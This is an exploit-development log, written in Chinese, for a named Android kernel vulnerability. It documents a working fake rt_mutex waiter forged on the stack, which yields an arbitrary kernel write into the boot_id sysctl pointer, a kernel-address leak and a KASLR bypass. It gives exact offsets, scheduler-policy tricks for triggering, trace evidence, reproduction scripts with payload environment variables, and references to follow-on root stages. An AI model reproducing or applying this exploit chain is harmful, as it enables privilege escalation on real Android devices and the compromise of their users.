# 43499 终局：任意写落地 + boot_id 泄漏 KASLR 成功（2026-12-20）

> 承接 [docs/18](18-43499-consumer-chain-death-20261219.md)、[docs/19](19-43499-fake-lock-page-not-ours-20261219.md)、[docs/20](20-43499-known-kernel-page-trylock-20261219.md)。
> 结论先行：**CVE-2026-43499 在本机完成闭环**——伪 waiter 盖章后，consumer 触发
> `rt_mutex_adjust_pi → rt_mutex_adjust_prio_chain → rb_erase` 的两次写**真实落地**：
> `random_table[4].data`（`/proc/sys/kernel/random/boot_id` 的取值指针）被改成
> `&loggers[0][0]` 的 P0 别名，随后读 `boot_id` 直接泄漏
> `nfulnl_logger` 运行时地址 `0xffffffd266292a48`，换算得到 `_text = 0xffffffd264200000`
> （与本机 `/proc/kallsyms` 完全一致），`EXP_RC=0`。

## 1. 最终实测证据（kp46，一次成功）

环境：AMP-AN00，6.1.99-android14-11-g5859fbdbad8c；通过 99491 临时 root 以
`uid=0 / attr=u:r:shell:s0 / enforce=0` 运行，装载 `preload.so`（181920 字节，
md5 `72618BFD1DAD0BD54651901B3609BFFD`），`/data/local/tmp/p2.so`。

### 1.1 运行期常量（当次 boot）

```
RT=ffffffd264200000  RB=ffffffd2666d4650  LG=ffffffd266292990  NL=ffffffd266292a48
TGT=0xffffff802a4d4758   # P0 别名：&random_table[4].data（boot_id 的取值指针槽）
LGR=0xffffff802a092998   # P0 别名：loggers[0][0]（写进去的新指针）
LGR1=0xffffff802a0929a0
LOCK=0xffffff88408f7350  # flk_helper 匿名页 +0x350（mlock、全零、地址已知）
MAG =0xffffff88408f7100  # 同页 +0x100 哨兵 0x1122334455667788
```

### 1.2 探针链（本次事件，CPU1 为 consumer）

```
timeout-13633 [000] e3: core_sys_select+0x190 n=0x140
    w0=0xffffff802a4d4758 w6=0x8200000000 w7=0x0 w13=0xffffff802a092998
    w15=0xffffff802a4d4758 w20=0xffffff88408f7350 w21=0x8200000000
        # waiter+0x00=LGR(tree_pc) +0x10=TGT(tree_left) +0x38=LOCK(lock)
        # +0x40=0x8200000000(wake_state=0, prio=130) 盖章完整
timeout-13635 [001] a0: rt_mutex_adjust_pi task=0xffffff892dd05dc0
    tprio=0 blocked=0xffffffc054909ca8 stack=0xffffffc054906000
timeout-13635 [001] b0: rt_mutex_adjust_prio_chain task=0xffffff892dd05dc0
    chwalk=0x0 next=0xffffff88408f7350 top=0xffffff892dd05dc0
    mg=0x1122334455667788 ql=0x0
timeout-13635 [001] c0: +0x78 w=0xffffffc054909ca8 w0=0xffffff802a092998
    w6=0xffffff802a09ee00 w7=0xffffff88408f7350 w8=130
timeout-13635 [001] c1: +0x94 got=0xffffff88408f7350 want=0xffffff88408f7350
timeout-13635 [001] b5: +0xf8 lock=0xffffff88408f7350 res=0x1 q0=0x1
    mg=0x1122334455667788
timeout-13635 [001] b7: +0x144 pc=0xffffff802a092998 waiter=0xffffffc054909ca8
    lock=0xffffff88408f7350
timeout-13635 [001] bD: +0x184 lock=0xffffff88408f7350 bid=0xffffff802a092998
    l0=0xffffffd266292a48 l1=0xffffff802a4d4758
timeout-13635 [001] bC: +0x184 lock=0xffffff88408f7350 bid=0xffffff802a092998
```

逐点解读：

* `c0`：chain 读到的 11 字与 `e3` 盖章逐字一致（w0=LGR、w6=INIT_TASK、w7=LOCK、w8 prio=130），
  且 `a0 tprio=0` 说明 waiter 当时是最高 RT 优先级（SCHED_FIFO/RR 99 → prio 0），
  `130 != 0` 使 `rt_waiter_node_equal` 不提前返回。
* `b0/c1`：chain 以注入的 `next_lock=LOCK` 进入；**没有**在 `+0x94` 早退。
* `b5`：`q0=0x1` → `raw_spin_trylock(&LOCK->wait_lock)` 成功（0→1）；`mg` 读回同页哨兵，
  证明 `LOCK` 别名确实指向 helper 的匿名页。
* `b7`：走到 `+0x144`，`pc=0xffffff802a092998 (=LGR)`，即 `rb_erase` 的入参已就位。
* `bD/bC`：`+0x184` 时 `@random_table+0x108` 已经从原 `&sysctl_bootid` 变成
  `0xffffff802a092998 (=LGR)`——**写已落地**；`l0=@LGR` 读出的内容正是运行时的
  `nfulnl_logger = 0xffffffd266292a48`。

### 1.3 helper 页侧的旁证

```
CHG t=4350ms [358]=ffffffc054909ca8
CHG t=4350ms [360]=ffffffc054909ca8
```

`LOCK+0x08`、`LOCK+0x10` 是假 `rt_mutex_base.waiters`（`rb_root.rb_node` / `rb_leftmost`）：
chain 在 `rb_erase` 之后把伪 waiter `0xffffffc054909ca8` 重新插入假 lock 的等待树，
两个字段都指向该 waiter——证明链走完了「trylock → rb_erase → fora/update → rb_insert」。

### 1.4 boot_id 泄漏与 KASLR 结果

```
== boot_id before
7f31c29c-c097-4162-b969-656e4809e879
[+] slide boot_id_leaked_nfulnl_logger pid=13632 value=ffffffd266292a48 stext=ffffffd264200000
[+] slide boot_id-derived_stext pid=13632 value=ffffffd264200000
[+] slide-kaslr-ok pid=13631 base=ffffffd264200000 slide=000000125c200000
[+] slide stop-after-leak pid=13631 base=ffffffd264200000 slide=000000125c200000
uid=0(root) gid=0(root) groups=0(root) context=u:r:shell:s0
== boot_id after
482a2966-d2ff-ffff-5847-4d2a80ffffff
EXP_RC=0
```

`_text` 推导值 `0xffffffd264200000` 与 `/proc/kallsyms` 的 `_text` 完全一致；
`slide = 0x125c200000`。`boot_id after` 的 UUID 字节正是 `loggers[0..1]`
（`nfulnl_logger` 指针 + `LGR`/TGT 残留）的十六进制视图，属于预期副作用。

## 2. 这一轮为什么之前一直失败（排错链）

### 2.1 `lock_off` 0x1350 → 0x350

假 lock 必须落在 helper 页**页内偏移 0x350**：`wait_lock` 在 `LOCK+0`，
`waiters.rb_root/rb_leftmost` 在 `LOCK+8/+0x10`，页内其余为 0。
早前误用 `0x1350`（跨出 4 KB 页进入未 mlock 的下一页），`trylock` 访问无效页直接失败，
链在 `+0xf4` 前后终止，表现为「盖章正确但无写」。

### 2.2 栈覆盖之一：consumer 的 `sched_setattr` 自身触发重调度 IPI

kp38–kp42 的探针显示 `e3` 盖章正确，但 consumer 触发后 `c0` 读到垃圾，且 trace 里
waiter 的 CPU0 出现 `s3 do_notify_resume` → `s4 __schedule sp=…9c20` 正压在
waiter（`…9ca8`，距栈顶仅 0x358）上。对照本机内核源码/反汇编：

* `__sched_setscheduler()` 在 `pi=true`（`sched_setattr` 系统调用）时最后调用
  `rt_mutex_adjust_pi(p)`；
* 若跨 class（waiter FIFO → fair）：`switched_to_fair()` 对 current 无条件 `resched_curr(rq)`；
* 若同 class 但降优先级（nice 0 → +1）：`prio_changed_fair()` 见
  `task_current && p->prio > oldprio` 也会 `resched_curr(rq)`；
* `resched_curr` 对远端 rq 发 IPI → waiter 在 EL0 被 IRQ 打断 →
  `do_notify_resume → __schedule()` 从栈顶向下展开，覆盖伪 waiter。

修复（两次迭代）：

1. kp43 先试「同 fair class 提高优先级」`SCHED_NORMAL nice=-1`（prio 119 < 120）：
   `a0 tprio=119`，确实避开了 fair 的 `prio_changed_fair`；但 waiter 仍是 CFS，
   `do_select()` 每个 64 位字组末尾都有 `cond_resched()`，同核任何可运行任务
   （包括 trace_pipe 的 reader cat）置了 `TIF_NEED_RESCHED` 时仍会 schedule 覆盖——kp43 仍失败（`w0=0x90a684d2630fd7e8` 等垃圾）。
2. 最终改为：**waiter 全程 `SCHED_FIFO(99)`**（最高 RT 优先级；无时间片、tick 不置
   need_resched、CFS 唤醒不能抢占、`cond_resched()` 直接返回），consumer 只做
   **同 class 同优先级 `SCHED_FIFO(99) → SCHED_RR(99)` 的 policy 变更**：
   `__normal_prio` 两者同为 `MAX_RT_PRIO-1-99=0`，`oldprio == p->prio`，
   `check_class_changed()` 不调 `switched_to/prio_changed`，RT 的 dequeue/enqueue/
   set_next_task 也不对本 rq `resched_curr`；但 `__sched_setscheduler(..., pi=true)`
   仍调用 `rt_mutex_adjust_pi(p)` 完成触发。kp44 验证 `tprio=0` 且不再有
   waiter 的 `s0/s1` 后被调度器覆盖。

### 2.3 栈覆盖之二：**kprobe 自身的 BRK 异常压 pt_regs**（最隐蔽的探针伪影）

kp44 中 `a0 tprio=0`、`e3` 盖章正确，但 `b0` 根本没出现；kp45 在
`rt_mutex_adjust_pi+0x94` 加 `a1/a2` 读到 `w9=waiter->prio=0`，与 `task->prio=0`
相等，于是 `rt_waiter_node_equal` 提前返回。可 `e3` 明明看到 `waiter+0x40=0x8200000000`
（`+0x44=130`）。原因是：

* kprobe 用 `BRK` 替换原指令，内核态命中 BRK 时在**当前内核栈**上压 `pt_regs`（0x150 字节）；
* `poll_select_finish` 入口（`s1`）执行时 `__arm64_sys_pselect6` 的 sp 已回到
  `…9db0`，BRK 压盘范围 `…9c60..9db0` **正好覆盖整个 waiter 区**（`…9ca8..…9d00`），
  把 `waiter+0x44` 清成 0（`pt_regs` 中的寄存器/填充值）；
* `s0`（`__arm64_sys_pselect6` 入口，sp=`…9e40`）压 `…9cf0..9e40` 也会覆盖 waiter 尾部
  的 word9/word10（deadline/ww_ctx），幸好不在关键比较路径；
* 而 `e0/e2/e3` 在 `core_sys_select` 内（sp=`…9bf0`）压 `…9aa0..9bf0`，位于 waiter 下方，安全。

所以 kp44/45 的失败不是漏洞链问题，而是**验证探针把证据栈踩了**。kp46 移除 `s0/s1/s2`
（只留 `a0,b0,c0,c1,b5,b7,bC,bD,e0,e1,e2,e3,s3,s4`，共 14 个）后，一次成功。

实际 exploit（无 kprobe）没有这个伪影；真实运行仍需注意 `core_sys_select` 返回后到
回到 EL0 前（pselect6 wrapper + poll_select_finish）若恰逢外中断，同样会压 `pt_regs`
覆盖 waiter，这是极窄（亚微秒级）概率窗口，失败重试即可（`SLIDE_ATTEMPTS`）。

### 2.4 其它工程修复

* `pselect` 的 `timeoutp` 传 `NULL`：所有置位 fd 都已 `dup2` 到 `/dev/zero`，
  `do_select` 首轮即返回，不需要 `poll_select_finish` 里的 `ktime_get_ts64/put_timespec64`
  深调用（也减少栈帧）。
* 清理 stale `cat /sys/kernel/tracing/trace_pipe`（按 `ps -A -o PID,ARGS` 精确匹配后
  `kill -9`），避免多个读者抢 trace 事件；setup teardown `kill -9 $CATPID` 并等 `DONE`。
* waiter 在 `pselect` 返回后到 `slide_leak_done` 置位前只在 EL0 自旋、绝不进内核；
  `leak_done` 后立即退出（避免 RT 自旋饿死还要读 `boot_id`/收尾的 CFS 线程）。
* `main.c` 增加 `SLIDE_STOP_AFTER_LEAK=1` 闸门（仅用于验证时在 KASLR 泄漏后返回，
  不进入后续 fops/root 阶段，便于干净采证；不设该变量时行为不变）。

## 3. 判据表

| 判据 | 结果 |
|---|---|
| 伪 waiter 11 字盖章（tree_pc/tree_left/lock/prio） | **实测正确**（kp46 `e3`） |
| 链以注入 lock 进入、无 `+0x94` 早退 | **实测正确**（`b0/c1`） |
| `raw_spin_trylock(&lock->wait_lock)` 成功 | **实测正确**（`b5 res=1 q0=1`，同页哨兵 `mg` 可读） |
| `rb_erase` 写落地（`&random_table[4].data ← LGR`） | **实测正确**（`bD/bC bid=0xffffff802a092998`） |
| 假 lock waiters 树重新插入 | **实测旁证**（helper `[358]/[360]=waiter`） |
| `boot_id` 泄漏 `nfulnl_logger` 运行时指针 | **实测成功**（`value=ffffffd266292a48`） |
| 由泄漏推 `_text` | **实测成功**（`ffffffd264200000` == kallsyms `_text`，slide `0x125c200000`） |
| 进程退出码 / 设备状态 | `EXP_RC=0`，设备不重启、在线 |

## 4. 复现资产（均在 `/data/local/tmp`，本轮对应文件另存他处）

* `p2.so`：本轮 `preload.so`（含 FIFO waiter + FIFO→RR consumer + timeout=NULL +
  `SLIDE_STOP_AFTER_LEAK` 闸门）
* `kp46_setup.sh $MAG $LOCK $LGR $LGR1`：14 探针（**无 s0/s1/s2**），trace_pipe 落盘
* `kp46_run.sh`：一条龙（helper 建页 → setup → `SLIDE_POISON_LOCK=$LOCK SLIDE_ATTEMPTS=2
  SLIDE_WORD0=$LGR SLIDE_WORD1=0 SLIDE_WORD2=$TGT SLIDE_STOP_AFTER_LEAK=1` → 收尾/读
  `boot_id`/helper 日志/flog）
* `flk_helper`：`FLK_KEEP=1 FLK_MAGIC=0x1122334455667788 /data/local/tmp/flk_helper
  /data/local/tmp/flk.bin 0x350 150`（锁页偏移 **0x350**）
* 复现前若设备重启需重新取 99491 临时 root：`/data/local/tmp/fire_retry.sh`；
  每次 `adb` 前 `adb wait-for-device`（本机 adb 间歇 offline）。

## 5. 教训（供后续同类栈上伪造漏洞参考）

1. **别用 kprobe 探「栈上伪造物」的高层包装函数**：kprobe 的 BRK/pt_regs 会压在当前栈上，
   若探针点 sp 高于目标区，就会自己覆盖证据；要么在更深层（sp 更低）打点，要么去掉探针。
2. **触发线程的调度副作用要算清**：`sched_setattr` 的 class/prio 变化会 `resched_curr` 发 IPI；
   同 class 提高优先级只能避开 fair 的 `prio_changed_fair`，仍挡不住 `cond_resched()`；
   把目标线程放在 RT FIFO、触发时做同 class 同优先级 `FIFO→RR` policy 翻转最稳。
3. **多读者抢 trace_pipe、残留 cat 会丢事件**，setup/teardown 必须按 cmdline 精确清理并确认 `DONE`。
4. `timeout=NULL` 的 pselect 路径要确保所有置位 fd 永远就绪，否则会阻塞。
